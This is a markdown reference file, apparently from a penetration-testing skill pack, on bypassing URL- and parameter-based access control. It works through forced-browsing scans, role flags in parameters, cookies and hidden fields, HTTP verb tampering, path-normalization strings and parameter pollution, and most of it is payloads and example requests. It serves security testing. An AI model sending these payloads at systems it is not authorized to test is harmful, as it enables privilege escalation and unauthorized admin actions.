# URL- & Parameter-Based Access Control

Two of the most common broken-access-control roots live in what the client puts in the
**URL** and the **parameters/cookies**: the app either gates a *function by its URL* (and the
URL can be reached/mangled) or decides a *role from a value the client sends* (and the value
can be flipped). This file is the deep version of catalog §B, §C, §D. Header- and
normalization-based 403 bypass is in `05`; this file owns forced browsing, parameter/cookie
role control, verb tampering, and parameter pollution. Legend: `‹…›` placeholder · `★`
high-signal · `⚑` gotcha.

---

## 1. Forced browsing to privileged URLs ★

**Concept.** The function is protected only by *not being linked*. Request the URL directly
as a low-priv or anonymous identity; if it runs, the gate was the UI, not the server
([PortSwigger](https://portswigger.net/web-security/access-control)).

**Where the URLs come from** (enumerate before brute-forcing, see `02`):
- JS bundles / source maps (route tables, `fetch`/`axios` URLs, GraphQL op strings).
- `robots.txt`, `sitemap.xml`, `/.well-known/`, HTML comments.
- Swagger/OpenAPI (`/v3/api-docs`, `/swagger-ui/`), WADL/WSDL, GraphQL introspection.
- Old/parallel versions and host variants (`/api/v1`, `/internal`, `admin.`).
- Error pages / stack traces that print controller or route names.

**Then wordlist the rest** (`09` for commands):
```bash
feroxbuster -u https://‹t› -w raft-medium-words.txt -H "Cookie: session=‹LOW-PRIV›"
ffuf -u https://‹t›/FUZZ -w admin-panels.txt -mc 200,201,204,301,302,401,403 \
     -H "Cookie: session=‹LOW-PRIV›"
```
⚑ Diff the *three* identities (anon / low / high). A path that is `200` for everyone but
should be gated is already broken; one that is `403` for low and `200` for high is the
target for §verb/§path/§header bypass (`05`).

**High-value forced-browse targets:** `/admin`, `/admin/users`, `/admin/users/all`,
`/admin/deleteUser`, `/admin/createUser`, `/admin/impersonate`, `/api/admin/*`,
`/users/export_all`, `/internal/*`, `/debug`, `/metrics`, `/actuator/*` (`08` has the list).

**Unpredictable-but-leaked URLs ⚑.** A hashed admin path (`/administrator-panel-yb556`) is
*not* a control; grep the JS/API for the literal string. If the server renders the admin menu
link only for admins but computes it client-side, the path is in the bundle for everyone.

---

## 2. Parameter-based access control ★

**Concept.** The server decides privilege from a **request-supplied value** instead of the
session. Anything the client sends is attacker-controlled, so the "control" is a suggestion.

### 2a. Query/body role parameters
PortSwigger lab shapes and the common field names
([PortSwigger](https://portswigger.net/web-security/access-control)):
```http
GET /login/home.jsp?admin=true HTTP/1.1
GET /login/home.jsp?role=1 HTTP/1.1
```
Flip the common flags/integers/strings:
```
?isAdmin=true   ?is_admin=1   ?admin=1   ?is_staff=true   ?superuser=1   ?verified=true
?role=admin     ?role=1       ?access_level=9   ?user_level=admin   ?tier=enterprise
?debug=1        ?test=1       ?preview=1   ?internal=1   ?edit=true
```
Full name/value lists in `08`.

### 2b. Hidden & disabled form fields ★
View source. Forms ship fields the UI hides but the server trusts:
```html
<input type="hidden" name="role" value="user">
<input name="account_type" value="standard" disabled>   <!-- browser won't send; you will -->
```
Submit them with elevated values:
```http
POST /account/update HTTP/1.1
Content-Type: application/x-www-form-urlencoded

name=x&role=admin&account_type=staff&price=0
```

### 2c. JSON body extension (mass assignment adjacency)
If the body echoes the user/object, add privileged keys the binder may accept (full treatment
in `06`):
```json
{"username":"x","email":"x@t","role":"admin","isAdmin":true,"groupId":1,"verified":true}
```

### 2d. Cookie-based role ★
A role stored in a cookie the server reads back is forgeable when it isn't signed/validated:
```http
Cookie: session=‹…›; Admin=true
Cookie: role=admin; usertype=1; level=9; account=premium
```
⚑ If the cookie is a signed/opaque token, this won't work — test by flipping one bit and
watching for a validation error vs silent acceptance.

### 2e. Forgeable "identity" params
An endpoint that infers the acting user from a param rather than the session:
```http
GET /api/profile?user_id=‹admin-id›          # app honors param over session → act-as
GET /dashboard?org=‹otherOrg›                 # tenant inferred from the URL
```
When the param names a *specific object/record* (not a function/identity), that is **IDOR** —
use `../idor` for id formats, discovery, and enumeration.

### 2f. Remove / null the restricting param ⚑
Dropping a restricting param can fall through to a privileged default:
```http
GET /account/update            # omit ?readonly=1 the UI always sends
?role=       ?permissions[]=    ?scope=        (empty → default-allow in some stacks)
```

### 2g. Type juggling the privilege field ⚑
A shallow validator passes a type the back-end coerces to admin/truthy:
```json
{"isAdmin":"true"}   {"isAdmin":1}   {"role":["admin"]}   {"role":{"name":"admin"}}   {"admin":[]}
```

---

## 3. HTTP verb / method tampering ★

**Concept.** Read/write/delete are separate handlers; the guard is often on one verb.
```http
GET    /api/user/9    403      ← the read is guarded
POST   /api/user/9    ?        ← try every other verb, session unchanged
PUT    /api/user/9    200      ← the write isn't
PATCH  /api/user/9
DELETE /api/user/9
HEAD   /api/user/9             ← may run the GET handler minus the auth filter
```
- **Policy keyed to one verb.** A platform rule `DENY POST /admin/deleteUser` is silent on
  `GET` — send `GET /admin/deleteUser?username=‹you›`
  ([PortSwigger](https://portswigger.net/web-security/access-control)).
- **Method override** when the edge blocks the real verb downstream of it:
  ```http
  POST /api/user/9 HTTP/1.1
  X-HTTP-Method-Override: DELETE          # also X-Method-Override, X-HTTP-Method
  ```
  ```http
  POST /api/user/9?_method=DELETE HTTP/1.1          # Rails/Laravel body/query override
  ```
- **Invented / case-variant methods ⚑.** `FOO`/`HACK` route to a default handler with no
  filter; `get`/`Post` may dodge a case-sensitive guard.
- **Cross-ref `../idor` §verb-tampering** for the object-level version of the same trick.

---

## 4. Path manipulation (overview; full set in `05`)

Path normalization sits between URL and header bypass. The one-liner: the **authz filter and
the router canonicalize the path differently**, so the same byte string means a public path to
one and the admin path to the other. The full enumerated set — case, `//`, `/./`, `/..;/`,
`%2e`, `%2f`, `%252f`, matrix params, trailing chars, Unicode, IIS/Tomcat quirks — lives in
`05` and the copy-paste list is in `08`. Always send with `curl --path-as-is` so your client
doesn't normalize the trick away.

Starter set to try on any `403` path:
```
/Admin   //admin   /./admin   /admin/.   /admin%2f   /admin/..;/   /admin%09   /admin%20
/admin#   /%2e/admin   /%252e/admin   /admin;/   /..;/admin   /admin.json
```

---

## 5. HTTP parameter pollution (HPP) ★

**Concept.** Duplicate a parameter; the guard/validator and the data/role layer may pick
different occurrences (first / last / concatenated / array)
([PayloadsAllTheThings](https://swisskyrepo.github.io/PayloadsAllTheThings/Insecure%20Direct%20Object%20References/)).
Use it on **role/privilege** params (function-level) as well as object ids.
```http
POST /account/update          role=user&role=admin
GET  /x?role=user&role=admin
# mixed locations count as pollution:
POST /account/update?role=admin          body: role=user
```
Platform picks: **PHP→last**, **ASP.NET→concatenated** (`user,admin`), **Express/Node→array**,
**JSP/Tomcat→first** — test both orders. Also JSON duplicate keys ⚑ (parser keeps first or
last, differing between validator and handler):
```json
{"role":"user","role":"admin"}        {"user_id":"‹me›","user_id":"‹admin›"}
```

---

## 6. Path/parameter parameter-pollution combos

Combine the above when a single trick is blocked:
- **HPP + verb:** duplicate the privileged param *and* switch to an unguarded verb.
- **Param + path:** `?role=admin` on a force-browsed/normalized admin path.
- **Cookie + param:** set `Cookie: role=admin` and `?role=admin` so whichever the server
  reads wins.
- **Identity param + routing header:** `?user_id=‹admin›` plus `X-User-Id:‹admin›` (`05`).

---

## Decision order for a blocked privileged URL

```
1. forced browse the raw URL as low-priv / anon           (§1)
2. flip any role/privilege param, cookie, hidden field    (§2)
3. verb tamper + method override                          (§3)
4. HPP on role/identity params                            (§5)
5. path normalization                                      (→ 05 §path)
6. routing / IP / Referer / identity headers               (→ 05)
```
After each step, re-run the identity check from `SKILL.md`: **under-privileged session +
privileged action performed = broken access control.** Automate the sweep with Burp
**Autorize**/**Auth Analyzer** (`09`).
